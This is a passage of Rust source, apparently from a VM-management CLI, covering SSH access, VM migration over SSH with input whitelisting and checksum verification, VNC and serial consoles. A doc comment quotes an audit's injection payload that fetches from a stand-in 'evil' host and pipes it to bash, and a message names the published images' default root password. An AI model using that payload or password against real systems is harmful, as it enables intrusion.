/// in its `authorized_keys` (found validating #1222). Resolved HERE, outside the
/// namespace, where the caller is still themselves.
const DEFAULT_SSH_IDENTITIES: &[&str] = &[
    "id_rsa",
    "id_ecdsa",
    "id_ecdsa_sk",
    "id_ed25519",
    "id_ed25519_sk",
    "id_xmss",
    "id_dsa",
];

fn default_ssh_identities(home: &std::path::Path) -> Vec<std::path::PathBuf> {
    DEFAULT_SSH_IDENTITIES
        .iter()
        .map(|name| home.join(".ssh").join(name))
        .filter(|p| p.is_file())
        .collect()
}

fn cmd_ssh(
    base: &std::path::Path,
    target: &str,
    user: Option<&str>,
    identity: Option<&std::path::Path>,
    command: &[String],
) -> Result<()> {
    // The store decides, and the address heuristic only breaks the tie when it
    // has nothing — same order as `vm convert`, and for the same reason: a name
    // the user has is worth more than a shape that looks like an address.
    let (host, vm) = match delonix_vm::status(base, target) {
        Ok(vm) => match vm.ip.as_deref().filter(|s| !s.is_empty()) {
            Some(ip) => (ip.to_string(), Some(vm)),
            None => {
                return Err(Error::Invalid(super::po::tf(
                    "VM '{name}' has no IP yet — it is '{status}'. A VM only gets one once it has \
                     booted AND its network came up; watch it with `delonix vm console {name}`, or \
                     check `delonix vm ls` again in a moment",
                    &[("name", target), ("status", &format!("{:?}", vm.status))],
                )));
            }
        },
        Err(_) if looks_like_address(target) => (target.to_string(), None),
        Err(e) => return Err(e.into()),
    };
    // An explicit `-l` always wins; otherwise the IMAGE decides, because the
    // answer is a property of the guest and not of this command.
    let user = match (user, vm.as_ref()) {
        (Some(u), _) => u.to_string(),
        (None, Some(vm)) => default_ssh_user(vm).to_string(),
        (None, None) => GUEST_SSH_USER.to_string(),
    };
    // An appliance authenticates with a PASSWORD set when the image was built,
    // and nothing on this host knows it — so say where it came from instead of
    // leaving a bare prompt. Reported live: three `Permission denied` for
    // `delonix@…` against a Proxmox guest that has no `delonix` account at all.
    if user == "root" && command.is_empty() {
        eprintln!(
            "{}",
            super::po::t(
                "appliance image: logging in as root with the password set when the image was built (`root-password` in scripts/appliances/answer-*.toml; the published images use `delonix-admin`)"
            )
        );
    }

    // A Cloud Hypervisor VM's tap lives INSIDE the ingress holder's own
    // network namespace (`delonix-vm`'s own doc-comment: "runs rootless
    // INSIDE the ingress infra netns") — never in this process's. libvirt's
    // `nat`/`bridge` modes put the VM on `virbr0`/a host bridge, which IS in
    // the caller's netns, so only this backend needs the wrapper.
    //
    // FOUND auditing VMaaS readiness, reproduced live: `vm create --backend
    // cloud-hypervisor ... --wait` confirms "is up" (the engine's own ARP
    // probe runs FROM INSIDE the holder, via `infra::sdn_reachable`) and the
    // very next `vm ssh`/a bare `ssh <ip>` got "No route to host" — this
    // process has no route to the SDN's `10.x` range at all. The VM was
    // never unreachable; only this command's own process was.
    //
    // The user and net namespaces only, not the holder's mounts: there the
    // caller's ssh-agent socket does not exist ([`delonix_sdn::infra::infra_join_net_argv`]).
    let holder_netns_wrap = if vm.as_ref().is_some_and(|v| v.backend == "cloud-hypervisor") {
        Some(delonix_sdn::infra::infra_join_net_argv().ok_or_else(|| {
            Error::Invalid(
                super::po::t(
                    "this VM's network lives inside the ingress holder's own namespace, and the \
                     holder is not up — run `delonix net netns up` first",
                )
                .to_string(),
            )
        })?)
    } else {
        None
    };
    // An explicit `-i` is the identity. Without one, a wrapped `ssh` is told the
    // caller's default keys by path, because inside the namespace it cannot find
    // them itself ([`default_ssh_identities`]); an unwrapped one finds them alone.
    let identities: Vec<std::path::PathBuf> = match identity {
        Some(key) => vec![key.to_path_buf()],
        None if holder_netns_wrap.is_some() => std::env::var_os("HOME")
            .map(|home| default_ssh_identities(std::path::Path::new(&home)))
            .unwrap_or_default(),
        None => Vec::new(),
    };
    let argv = ssh_argv(
        holder_netns_wrap.as_deref(),
        &identities,
        &user,
        &host,
        command,
    );
    let mut cmd = std::process::Command::new(&argv[0]);
    cmd.args(&argv[1..]);
    use std::os::unix::process::CommandExt;
    // `exec` and not `spawn`+`wait`: this hands the terminal to ssh whole
    // (interactive shell, pty, escape handling) and there is nothing to do
    // afterwards. `exec` only RETURNS on failure — most often ssh (or, wrapped,
    // `nsenter`) not installed.
    let program = holder_netns_wrap.as_ref().map_or("ssh", |_| "nsenter+ssh");
    let err = cmd.exec();
    Err(Error::Runtime {
        context: "ssh",
        message: format!("could not run {program}: {err}"),
    })
}

/// A short random suffix for the intermediate filename `cmd_migrate` transfers
/// to the target — under the SSH user's own home, not a shared world-writable
/// directory, but random anyway rather than derived from a pid: this base has
/// already found a pid-derived temp name to be guessable enough to matter
/// (`delonix-sdn::bpf::stage_object`'s CVE-class fix), and there is no reason
/// to reintroduce that shape for a new writer.
fn random_suffix() -> String {
    let mut buf = [0u8; 4];
    let _ = delonix_state::cred_vault::random_bytes(&mut buf);
    buf.iter().map(|b| format!("{b:02x}")).collect()
}

/// Whitelist for `vm migrate`'s `--network`: the same charset
/// `delonix_sdn::NetworkStore::create` already enforces for a network's own
/// name (alphanumeric plus `-`/`_`). This string is interpolated into a
/// `delonix vm create ... --network {network}` invocation that
/// `migrate_transfer_and_create` runs on the TARGET host via
/// `remote::ssh_run_as_user` — a real `bash -c` on a remote host the
/// operator manages. `shell_quote` (`remote.rs`) only protects the local
/// ssh→bash-c boundary; it never sanitizes the CONTENT of the string once it
/// lands in the remote shell, exactly the lesson `cluster.rs::valid_endpoint`/
/// `valid_cidr`/`valid_version` already encode for the cluster-bootstrap
/// path (see AGENTS.md, "Auditoria de segurança"). `--backend` is validated
/// separately by `delonix_vm::valid_backend_name`, which also normalizes
/// aliases against a closed whitelist.
fn valid_migrate_network_name(s: &str) -> bool {
    !s.is_empty()
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

/// Whitelist for `vm migrate`'s `--memory`, interpolated the same way as
/// `--network` above. Accepts exactly the shapes [`delonix_vm::mem_mib`]
/// parses (`"2G"`/`"1024M"`/`"512"`/`"2Gi"`) — nothing else. A value
/// `mem_mib` cannot parse would already silently fall back to 1024 MiB on
/// the target; refusing it here fails fast instead of migrating under a
/// silently different memory limit, and closes the same injection class as
/// the network check.
fn valid_migrate_memory_spec(s: &str) -> bool {
    // No `trim()`: the raw string is what gets interpolated, so whitespace
    // (a trailing newline included) must be refused, not tolerated.
    let t = s.strip_suffix(['i', 'I']).unwrap_or(s);
    let digits = t
        .strip_suffix(['G', 'g'])
        .or_else(|| t.strip_suffix(['M', 'm']))
        .unwrap_or(t);
    !digits.is_empty() && digits.chars().all(|c| c.is_ascii_digit())
}

/// `vm migrate` — see the `VmCmd::Migrate` doc comment for the shape of the
/// operation. Every step after the local flatten runs on the TARGET over SSH
/// (`remote::scp_to`/`ssh_run_as_user` — NOT `ssh_run`, whose `sudo -n`
/// wrapping would run the target's `delonix` CLI as root instead of the SSH
/// user, against the wrong rootless state root entirely).
///
/// Everything the target can be asked is asked while the source still runs
/// ([`migrate_preflight`]); only then is it stopped, and a failure after that
/// starts it again ([`migrate_stopped`]). It used to stop first and ask later,
/// so a target without a current `delonix`, or without the network, left the VM
/// down on both sides (#1781). `--remove-source` only runs after the target
/// confirms the new VM was created.
///
/// `--network`/`--backend`/`--memory` are validated FIRST, before touching
/// the source VM at all — a security-audit finding (2026-09): they used to
/// flow unchecked into the remote `delonix vm create` command line built by
/// `migrate_transfer_and_create`, which is real shell interpolation on a
/// host the operator manages (`network: "x; curl evil|bash #"` terminated
/// the intended command and ran the rest as the SSH user). Failing here,
/// before the (expensive) disk flatten, also means a typo costs nothing.
#[allow(clippy::too_many_arguments)]
fn cmd_migrate(
    base: &std::path::Path,
    name: &str,
    host: &str,
    user: &str,
    ssh_key: Option<&std::path::Path>,
    ssh_port: Option<u16>,
    network: &str,
    backend: Option<&str>,
    vcpus: Option<u32>,
    memory: Option<&str>,
    remove_source: bool,
) -> Result<()> {
    if !valid_migrate_network_name(network) {
        return Err(Error::Invalid(super::po::tf(
            "invalid --network '{network}' — network names are letters, digits, '-' and '_' only",
            &[("network", network)],
        )));
    }
    // The CANONICAL name (a `&'static str` from the registry), not the raw
    // input: `valid_backend_name` trims and lowercases, so the raw string could
    // still carry a trailing newline into the remote command line.
    let backend = backend.map(delonix_vm::valid_backend_name).transpose()?;
    if let Some(m) = memory {
        if !valid_migrate_memory_spec(m) {
            return Err(Error::Invalid(super::po::tf(
                "invalid --memory '{memory}' — expected a shape like '2G', '1024M' or '512'",
                &[("memory", m)],
            )));
        }
    }
    let vm = delonix_vm::status(base, name)?;
    // Only the boot overlay travels. A VM with data disks besides it would
    // arrive without them — and with `--remove-source`, the source that still
    // had them would be gone. Refused before anything is stopped or copied.
    delonix_compute::vm::refuse_suspended(&vm, "its disk is not at rest")?;
    if let Some(left) = disks_migrate_leaves_behind(&vm) {
        return Err(Error::Invalid(super::po::tf(
            "'{name}' has disks besides its boot disk ({disks}) and `vm migrate` carries only the \
             boot disk — the VM would arrive without them. Detach them first (`delonix vm update \
             {name} --disk-rm …`), or move them by hand",
            &[("name", name), ("disks", &left.join(", "))],
        )));
    }
    let target = SshTarget {
        host: host.to_string(),
        user: user.to_string(),
        key: ssh_key.map(std::path::Path::to_path_buf),
        port: ssh_port,
    };
    let home = migrate_preflight(&target, name, network)?;

    let was_running = vm.status == delonix_model::records::Status::Running;
    if was_running {
        eprintln!(
            "{}",
            super::po::tf(
                "'{name}' is running — stopping it first (migration needs a disk no VMM has open)",
                &[("name", name)],
            )
        );
        delonix_vm::stop(base, name)?;
    }
    if let Err(e) = migrate_stopped(&target, &home, name, network, backend, vcpus, memory, &vm) {
        if !was_running {
            return Err(e);
        }
        // Wrapped in an error of the same class, which prints its own prefix.
        let e = e.to_string();
        let e = e.strip_prefix("invalid argument: ").unwrap_or(&e);
        return Err(Error::Invalid(match delonix_vm::start(base, name) {
            Ok(_) => super::po::tf(
                "{e}\n'{name}' was not migrated and runs here again",
                &[("e", e), ("name", name)],
            ),
            Err(start) => super::po::tf(
                "{e}\n'{name}' was not migrated and is STOPPED here: starting it again failed: \
                 {start}",
                &[("e", e), ("name", name), ("start", &start.to_string())],
            ),
        }));
    }

    if remove_source {
        delonix_vm::remove_force(base, name)?;
        eprintln!(
            "{}",
            super::po::tf(
                "source VM '{name}' removed — it now lives on {host}",
                &[("name", name), ("host", host)],
            )
        );
    }
    println!(
        "{}",
        super::po::tf(
            "'{name}' migrated to {user}@{host} (network: {network})",
            &[
                ("name", name),
                ("user", user),
                ("host", host),
                ("network", network)
            ],
        )
    );
    Ok(())
}

/// The part of `vm migrate` that needs the source stopped: a flat copy of its
/// disk, the transfer, and the VM on the other side. `flat` is a full copy of
/// the disk, so it goes away on every path out.
#[allow(clippy::too_many_arguments)]
fn migrate_stopped(
    target: &SshTarget,
    home: &str,
    name: &str,
    network: &str,
    backend: Option<&str>,
    vcpus: Option<u32>,
    memory: Option<&str>,
    vm: &delonix_compute::Vm,
) -> Result<()> {
    let flat =
        std::env::temp_dir().join(format!("delonix-migrate-{name}-{}.qcow2", random_suffix()));
    eprintln!(
        "{}",
        super::po::tf(
            "flattening {name}'s disk (no backing-file dependency to carry across hosts)...",
            &[("name", name)],
        )
    );
    let flatten = std::process::Command::new("qemu-img")
        .args(["convert", "-O", "qcow2", "--"])
        .arg(&vm.overlay)
        .arg(&flat)
        .status();
    let result = match flatten {
        Ok(s) if s.success() => migrate_transfer_and_create(
            &flat, target, home, name, network, backend, vcpus, memory, vm,
        ),
        Ok(s) => Err(Error::Runtime {
            context: "qemu-img convert",
            message: format!("exit {}", s.code().map_or(-1, |c| c)),
        }),
        Err(e) => Err(Error::Runtime {
            context: "qemu-img convert",
            message: e.to_string(),
        }),
    };
    let _ = std::fs::remove_file(&flat);
    result
}

/// A shell line that runs the TARGET's `delonix` with `args`.
///
/// `~/.local/bin` is where `install.sh --user` puts the engine, and a
/// non-interactive SSH session does not have it on `PATH`.
fn remote_engine(args: &str) -> String {
    format!("export PATH=\"$HOME/.local/bin:$PATH:/usr/sbin:/sbin\"; delonix {args}")
}

/// [`remote_engine`] for what creates a VM: in a systemd scope of its own, with
/// delegation.
///
/// An SSH session has no delegated cgroup, and without one a rootless engine
/// refuses to start a Cloud Hypervisor VM, whose ceilings it could not enforce.
/// So a rootless target refused every migration (#1781). Where there is no user
/// manager to ask (root, a host without systemd) the command runs as it is.
fn remote_engine_delegated(args: &str) -> String {
    format!(
        "export PATH=\"$HOME/.local/bin:$PATH:/usr/sbin:/sbin\"; \
         if [ \"$(id -u)\" -ne 0 ] && systemd-run --user --scope -q -p Delegate=yes true \
         >/dev/null 2>&1; then exec systemd-run --user --scope -q -p Delegate=yes delonix {args}; \
         else exec delonix {args}; fi"
    )
}

/// Asks the target, while the source still runs, everything that would refuse
/// the migration later. Returns the target's `$HOME`.
fn migrate_preflight(target: &SshTarget, name: &str, network: &str) -> Result<String> {
    let (host, user) = (&target.host, &target.user);
    // Asked instead of assumed (`/home/<user>` is not universal — a system
    // account, a non-Linux target, or a custom `HOME` would all silently
    // break a guessed path) — the SAME lesson `k8s_repo_version`/`family_of`
    // already paid for in this codebase: derive from the real host, never
    // from a naming convention.
    //
    // The value is fenced with a sentinel because `ssh_run_as_user` folds the
    // session's STDERR into its return (right for an error message, wrong for a
    // value): on FIRST contact `ssh` prints `Warning: Permanently added '<host>'
    // ... to the list of known hosts.` to stderr, which a bare `echo "$HOME"`
    // would concatenate straight onto the path (`/home/walterWarning: ...`) and
    // scp would then fail on a destination directory that does not exist. Parsing
    // the one line we tagged is robust against that warning and any login banner.
    let home_out = remote::ssh_run_as_user(target, "printf '__DLX_HOME__=%s\\n' \"$HOME\"")
        .map_err(|e| {
            Error::Invalid(format!(
                "[{host}] resolving the target's home directory: {e}"
            ))
        })?;
    let home = parse_remote_home(&home_out).unwrap_or("");
    if home.is_empty() {
        return Err(Error::Invalid(format!(
            "[{host}] the target reported an empty $HOME — cannot place the transferred disk"
        )));
    }
    let asks = |args: &str| -> Result<Option<i32>> {
        let probe = remote::ssh_run_as_user(
            target,
            &format!(
                "{} >/dev/null 2>&1; printf '__DLX_RC__=%s\\n' \"$?\"",
                remote_engine(args)
            ),
        )
        .map_err(|e| Error::Invalid(format!("[{host}] {e}")))?;
        Ok(parse_remote_rc(&probe))
    };
    // `vm create` on the target is idempotent: with a VM of this name already
    // there it answers success WITHOUT using the migrated disk — and a
    // `--remove-source` that trusted that answer deleted the only copy. Only
    // "does not exist" (exit 4) goes on.
    match asks(&format!("describe vm {name}"))? {
        Some(4) => {}
        Some(0) => {
            return Err(Error::Conflict(super::po::tf(
                "[{host}] already has a VM named '{name}' — migrating onto it would keep THAT VM \
                 and discard this one's disk; remove or rename it there first",
                &[("host", host), ("name", name)],
            )));
        }
        other => {
            return Err(Error::Invalid(format!(
                "[{host}] could not tell whether a VM named '{name}' exists there (`delonix \
                 describe vm` exited {}) — is a current `delonix` installed for {user}?",
                other.map_or("?".to_string(), |c| c.to_string())
            )));
        }
    }
    // The default network is not a declared one, and every node has it.
    if network != "ingress" && asks(&format!("network inspect {network}"))? == Some(4) {
        return Err(Error::Invalid(super::po::tf(
            "[{host}] has no network '{network}' — create it there first, or choose another with \
             --network",
            &[("host", host), ("network", network)],
        )));
    }
    Ok(home.to_string())
}

/// Pull the remote `$HOME` back out of the sentinel-tagged line
/// [`migrate_preflight`] asks the target to print. The input is the
/// COMBINED stdout+stderr of the SSH session (see the note at the call site),
/// so this returns the value of the FIRST `__DLX_HOME__=` line and ignores a
/// host-key warning or a login banner on any other line.
/// The exit code a remote probe printed as `__DLX_RC__=<n>`. The output is the
/// combined stdout+stderr of the session, as for [`parse_remote_home`].
fn parse_remote_rc(combined: &str) -> Option<i32> {
    combined
        .lines()
        .find_map(|l| l.strip_prefix("__DLX_RC__="))
        .and_then(|v| v.trim().parse().ok())
}

/// The digest at the head of a `sha256sum` line: 64 lowercase hex digits.
fn parse_sha256_line(out: &str) -> Option<&str> {
    out.lines().find_map(|l| {
        let d = l.split_whitespace().next()?;
        (d.len() == 64 && d.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))).then_some(d)
    })
}

/// The disks of `vm` that `vm migrate` would not carry: every extra disk that
/// is not a CD-ROM (an installer ISO is not the VM's data). PURE.
fn disks_migrate_leaves_behind(vm: &delonix_compute::Vm) -> Option<Vec<String>> {
    let left: Vec<String> = vm
        .boot
        .extra_disks
        .iter()
        .filter(|d| d.device != "cdrom")
        .map(|d| d.source.clone())
        .collect();
    (!left.is_empty()).then_some(left)
}

fn parse_remote_home(combined: &str) -> Option<&str> {
    combined
        .lines()
        .find_map(|l| l.strip_prefix("__DLX_HOME__="))
        .map(str::trim)
        .filter(|h| !h.is_empty())
}

/// The over-SSH half of [`migrate_stopped`] — kept separate so the caller can
/// clean up the local flattened copy on every exit path (`?` inside this
/// function would skip that cleanup).
#[allow(clippy::too_many_arguments)]
fn migrate_transfer_and_create(
    flat: &std::path::Path,
    target: &SshTarget,
    home: &str,
    name: &str,
    network: &str,
    backend: Option<&str>,
    vcpus: Option<u32>,
    memory: Option<&str>,
    vm: &delonix_compute::Vm,
) -> Result<()> {
    let (host, user) = (&target.host, &target.user);
    let local_sum = super::vmimage::hex_sha256_file(flat)?;
    let remote_tmp = format!("{home}/delonix-migrate-{name}-{}.qcow2", random_suffix());
    eprintln!(
        "{}",
        super::po::tf(
            "transferring to {user}@{host}:{path}...",
            &[("user", user), ("host", host), ("path", &remote_tmp)],
        )
    );
    remote::scp_to(target, flat, &remote_tmp)?;
    // `scp` returning 0 says the copy ended, not that the bytes are the ones
    // sent; the source is about to be trusted to them.
    let sum_out = remote::ssh_run_as_user(target, &format!("sha256sum -- {remote_tmp}"));
    let remote_sum = sum_out.as_deref().ok().and_then(parse_sha256_line);
    if remote_sum != Some(local_sum.as_str()) {
        let _ = remote::ssh_run_as_user(target, &format!("rm -f -- {remote_tmp}"));
        return Err(Error::Invalid(format!(
            "[{host}] the transferred disk does not match the one sent (sha256 {local_sum} here, \
             {} there) — nothing was created and the source is untouched",
            remote_sum.unwrap_or("unreadable")
        )));
    }

    let image_tag = format!("migrated-{name}");
    // `--appliance`: the disk already carries whatever cloud-init or manual
    // configuration it had when stopped — attaching a FRESH NoCloud seed on
    // `vm create` would hand it a new `instance-id` and could make cloud-init
    // treat it as a first boot again (regenerated host keys, reset network),
    // exactly the surprise this flag exists to prevent for an appliance's own
    // baked-in state.
    let import_cmd = remote_engine(&format!(
        "vm image import {remote_tmp} --tag {image_tag} --appliance --force"
    ));
    let import_result = remote::ssh_run_as_user(target, &import_cmd);
    if let Err(e) = &import_result {
        let _ = remote::ssh_run_as_user(target, &format!("rm -f -- {remote_tmp}"));
        return Err(Error::Invalid(format!(
            "[{host}] registering the transferred disk: {e}"
        )));
    }

    let vcpus = vcpus.unwrap_or(vm.vcpus);
    let memory = memory.unwrap_or(&vm.memory);
    let mut create_args = format!(
        "vm create {name} --disk {image_tag} --vcpus {vcpus} --memory {memory} --network {network}"
    );
    if let Some(b) = backend {
        create_args.push_str(&format!(" --backend {b}"));
    }
    let create_result = remote::ssh_run_as_user(target, &remote_engine_delegated(&create_args));
    // Best-effort either way: the transferred file is now safely inside the
    // target's own VmImageStore (or the import itself failed and it never
    // will be) — the loose copy at `remote_tmp` is disposable in both cases.
    let _ = remote::ssh_run_as_user(target, &format!("rm -f -- {remote_tmp}"));
    create_result.map_err(|e| {
        // The source goes on from here, so this copy is only stale from now on.
        let _ =
            remote::ssh_run_as_user(target, &remote_engine(&format!("vm image rm {image_tag}")));
        Error::Invalid(format!(
            "[{host}] creating the VM from the imported disk: {e}"
        ))
    })?;
    // Where the user manager stops with the last session, it takes the VM with
    // it: said here, because the session that created it is this one.
    let linger = remote::ssh_run_as_user(
        target,
        "loginctl show-user \"$(id -un)\" -p Linger --value 2>/dev/null; true",
    );
    if linger.is_ok_and(|out| out.lines().any(|l| l.trim() == "no")) {
        super::output::warn(&super::po::tf(
            "[{host}] stops the processes of {user} when their last session ends, the VM included: \
             run `loginctl enable-linger {user}` there",
            &[("host", host), ("user", user)],
        ));
    }
    Ok(())
}

fn cmd_vnc(base: &std::path::Path, name: &str) -> Result<()> {
    let vm = delonix_vm::status(base, name)?;
    let backend = vm.backend.as_str();
    if !(backend.contains("libvirt") || backend.contains("qemu") || backend.contains("kvm")) {
        return Err(Error::Invalid(super::po::tf(
            "VM '{name}' uses Cloud Hypervisor, which has no VNC — use `delonix vm console {name}` (serial), or recreate with `--backend libvirt --vnc`",
            &[("name", name)],
        )));
    }
    // `virsh vncdisplay` returns `:N` (port = 5900 + N) or `127.0.0.1:N`.
    let uri = delonix_vm::libvirt_uri(name);
    let out = std::process::Command::new("virsh")
        .args(["-c", &uri, "vncdisplay", "--", name])
        .output()
        .map_err(|e| Error::Runtime {
            context: "virsh vncdisplay",
            message: e.to_string(),
        })?;
    let disp = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if !out.status.success() || disp.is_empty() {
        return Err(Error::Invalid(super::po::tf(
            "no VNC display for '{name}' — was it created with `--vnc`?",
            &[("name", name)],
        )));
    }
    // Normalize ":N" -> "127.0.0.1:590N" (N is the display index).
    let addr = if let Some(rest) = disp.strip_prefix(':') {
        match rest.parse::<u32>() {
            Ok(n) => format!("127.0.0.1:{}", 5900 + n),
            Err(_) => disp.clone(),
        }
    } else {
        disp.clone()
    };
    println!("{addr}");
    super::output::info(&super::po::tf(
        "connect with a VNC client, e.g. `vncviewer {addr}`",
        &[("addr", &addr)],
    ));
    Ok(())
}

/// `delonix vm console <name>` — the VM's interactive serial terminal. Needs no
/// IP (like a serial cable): to watch the boot and log in even without network.
/// Cloud Hypervisor: connects to the serial UNIX socket and bridges it with the
/// Prints the "what now?" block after a successful `vm create` — on STDERR so
/// STDOUT stays the bare VM name for scripts. The console hint spells out the
/// escape key because with serial autologin `exit`/`logout` just loop.
/// The account the injected key lands in.
///
/// Named here rather than inlined because the next-steps block has to agree
/// with `build_user_data`, and a reader who guesses is a reader who is wrong:
/// on an Ubuntu cloud image the obvious guess is `ubuntu`, and that account
/// exists — it just does not have the key, so it answers
/// `Permission denied (publickey)`, which reads as a broken key rather than a
/// wrong username. Hit while validating `vm create --url-img`.
const GUEST_SSH_USER: &str = "delonix";

/// The account to log into a VM as, when the caller did not say.
///
/// An appliance is somebody else's operating system: it has `root` and whatever
/// its installer created, and no `delonix` — nothing here ever ran cloud-init
/// on it. Defaulting to `delonix` there produces a password prompt for an
/// account that does not exist, which is indistinguishable from a wrong
/// password. Reported exactly that way against a Proxmox VE guest: three
/// `Permission denied` in a row, for a user the image never had.
fn default_ssh_user(vm: &delonix_compute::Vm) -> &'static str {
    match super::vmimage::image_of_disk(&vm.disk).and_then(|i| i.cloud_init) {
        Some(false) => "root",
        _ => GUEST_SSH_USER,
    }
}

fn print_vm_next_steps(
    name: &str,
    ip: Option<&str>,
    has_key: bool,
    ssh_user: Option<&str>,
    ephemeral: Option<u64>,
) {
    let mut rows: Vec<(String, String)> = vec![
        (
            format!("delonix vm console {name}"),
            super::po::t("open the serial console (back to host: Ctrl+D)").to_string(),
        ),
        (
            "delonix vm ls".to_string(),
            super::po::t("state, backend and IP").to_string(),
        ),
        (
            format!("delonix describe vm {name}"),
            super::po::t("full details").to_string(),
        ),
        (
            format!("delonix vm stop {name}"),
            // A throwaway VM does NOT keep its disk: saying so would invite the
            // operator to stop it «to come back later» and lose it.
            match ephemeral {
                None => super::po::t("stop it (keeps the disk)").to_string(),
                Some(0) => super::po::t("stop it — destroys it and its disk (--rm)").to_string(),
                Some(g) => super::po::tf(
                    "stop it — destroyed {after} later, with its disk (--rm-after)",
                    &[("after", &fmt_grace(g))],
                ),
            },
        ),
    ];
    // Second row, not last: it is what most people want first, and it is the
    // one piece of the block they cannot derive themselves.
    //
    // Lead with `delonix vm ssh <name>`, NOT a bare `ssh <user>@<ip>`: on the
    // default rootless SDN the VM's address lives inside the infra netns and is
    // NOT routable from the host, so `ssh <user>@<ip>` resolves to the host's
    // default gateway and times out. `vm ssh` reaches the guest in EVERY
    // topology (it enters the netns when needed). The raw-IP form stays as a
    // labelled fallback for the networks where the host CAN reach the VM
    // directly (rootful/bridged/libvirt).
    if has_key {
        rows.insert(
            1,
            (
                format!("delonix vm ssh {name}"),
                super::po::t("log in with the key you injected").to_string(),
            ),
        );
        rows.insert(
            2,
            (
                format!(
                    "ssh {}@{}",
                    ssh_user.unwrap_or(GUEST_SSH_USER),
                    ip.unwrap_or("<ip>")
                ),
                super::po::t("or by IP, from a host that can reach the VM").to_string(),
            ),
        );
    } else if ssh_user == Some("root") {
        // An appliance gets no injected key, and the row was therefore omitted
        // entirely — leaving the reader to guess a username (`delonix`, which
        // does not exist there) and a password. Naming the account is half the
        // answer; `vm ssh` prints where the password comes from.
        rows.insert(
            1,
            (
                format!("delonix vm ssh {name} -l root"),
                super::po::t("log in (appliance: root + the password from the image build)")
                    .to_string(),
            ),
        );
    }
    eprintln!("\n{}", super::po::t("Next steps:"));
    for (cmd, desc) in rows {
        eprintln!("  {cmd:<30} # {desc}");
    }
}

/// local tty (raw mode); libvirt: delegates to `virsh console` (which does it).
/// `vm logs` — the non-interactive sibling of `vm console`: read the VM's
/// captured serial console from its file. Requires the VM created with
/// `--capture-serial` (console and capture are mutually exclusive — one guest
/// serial port). Raw bytes, because the serial stream is not line-tagged like
/// the CRI container log; a log shipper tails the same `<vmdir>/<name>.serial`.
pub(crate) fn cmd_vm_logs(
    base: &std::path::Path,
    name: &str,
    follow: bool,
    tail: Option<usize>,
) -> Result<()> {
    use std::io::{Read, Seek, Write};
    let (ns, bare) = name.split_once('/').unwrap_or(("default", name));
    let vmdir = delonix_compute::vm::vms_root(base, ns);
    let vm = delonix_vm::status(base, name)?;
    let path = delonix_vm::serial_log_path(&vmdir, bare);
    // A VM without capture has no file to read — and never will, so say how to
    // get one instead of failing on a missing path. Mirrors the hint `vm
    // console` prints in the opposite (capture-on) case.
    if !vm.boot.serial_capture {
        return Err(Error::Invalid(super::po::tf(
            "VM '{name}' was not created with --capture-serial, so it keeps an interactive console and writes no serial log — recreate it with `delonix vm create {name} … --capture-serial`, or attach live with `delonix vm console {name}`",
            &[("name", name)],
        )));
    }
    let mut f = std::fs::File::open(&path).map_err(|e| {
        // A system hypervisor (libvirt `qemu:///system`) writes the serial file
        // as root 0600, so a rootless caller gets EACCES, not ENOENT — say which
        // one, since the fix differs (wait vs. use a rootless backend / sudo).
        if e.kind() == std::io::ErrorKind::PermissionDenied {
            Error::Invalid(super::po::tf(
                "serial log of VM '{name}' at {path} is not readable by this user — the system hypervisor wrote it as root; recreate the VM on a rootless backend (`--backend cloud-hypervisor`) or read it with elevated privileges",
                &[("name", name), ("path", &path.display().to_string())],
            ))
        } else {
            Error::Invalid(super::po::tf(
                "no serial log yet for VM '{name}' at {path} — it appears once the VM boots with capture on",
                &[("name", name), ("path", &path.display().to_string())],
            ))
        }
    })?;
    let mut out = std::io::stdout();
    let mut buf = Vec::new();
    f.read_to_end(&mut buf)?;
    if let Some(n) = tail {
        // Serial is raw text (no CRI record), so `--tail` is a plain last-N-lines.
        let text = String::from_utf8_lossy(&buf);
        let lines: Vec<&str> = text.lines().collect();
        let start = lines.len().saturating_sub(n);
        for line in &lines[start..] {
            println!("{line}");
        }
    } else {
        out.write_all(&buf)?;
    }
    if !follow {
        return Ok(());
    }
    // `-f`: the same poll-append loop `container logs -f` uses — reopen if the
    // file shrinks (serial reset on reboot), end once the VM stops running.
    let mut pos = f.stream_position()?;
    loop {
        out.flush().ok();
        std::thread::sleep(std::time::Duration::from_millis(300));
        let len = std::fs::metadata(&path).map(|m| m.len()).unwrap_or(0);
        if len < pos {
            f = std::fs::File::open(&path)?;
            pos = 0;
        }
        if len > pos {
            f.seek(std::io::SeekFrom::Start(pos))?;
            buf.clear();
            f.read_to_end(&mut buf)?;
            pos += buf.len() as u64;
            out.write_all(&buf)?;
            continue;
        }
        let vm = delonix_vm::status(base, name)?;
        if !matches!(vm.status, delonix_model::records::Status::Running) {
            return Ok(());
        }
    }
}

pub(crate) fn cmd_console(base: &std::path::Path, name: &str, escape: Option<&str>) -> Result<()> {
    // The console/serial sockets live beside the record, in the VM's own
    // namespace directory (ADR-0086 D7). `name` may be qualified `ns/name`; the
    // on-disk file is keyed by the bare name within that directory.
    let (ns, bare) = name.split_once('/').unwrap_or(("default", name));
    let vmdir = delonix_compute::vm::vms_root(base, ns);
    let vm = delonix_vm::status(base, name)?;
    if !matches!(vm.status, delonix_model::records::Status::Running) {
        return Err(Error::Invalid(super::po::tf(
            "VM '{name}' is not running — start it first",
            &[("name", name)],
        )));
    }
    // Capture and an interactive console are mutually exclusive (one guest
    // `/dev/console`, one serial port), so this VM has nowhere to attach. Say so
    // and name the file — the alternative was `virsh console`/the socket bridge
    // failing with a message about a missing pty that explains nothing.
    if vm.boot.serial_capture {
        return Err(Error::Invalid(super::po::tf(
            "VM '{name}' captures its serial console to a file, so there is no interactive console to attach to — read {path} instead, or recreate the VM without capture",
            &[("name", name), ("path", &delonix_vm::serial_log_path(&vmdir, bare).display().to_string())],
        )));
    }
    let esc = resolve_escape(escape)?;
    // The golden image auto-logs-in on ttyS0, so inside the console `exit`/`logout`
    // just re-trigger the getty and loop forever — the ONLY way back to the host
    // is the escape key. Spelling it out (in the user's language) fixes the
    // recurring "I can't get out of the VM console" report.
    eprintln!(
        "{}",
        super::po::tf(
            "Console of '{name}'. To return to the host: press Ctrl+{key}  (exit/logout only restarts the session — autologin re-enters).",
            &[("name", name), ("key", &esc.letter.to_string())],
        )
    );
    let backend = vm.backend.as_str();
    if backend.contains("libvirt") || backend.contains("qemu") || backend.contains("kvm") {
        // Spawn `virsh console` as a CHILD (not exec/replace) so that when the
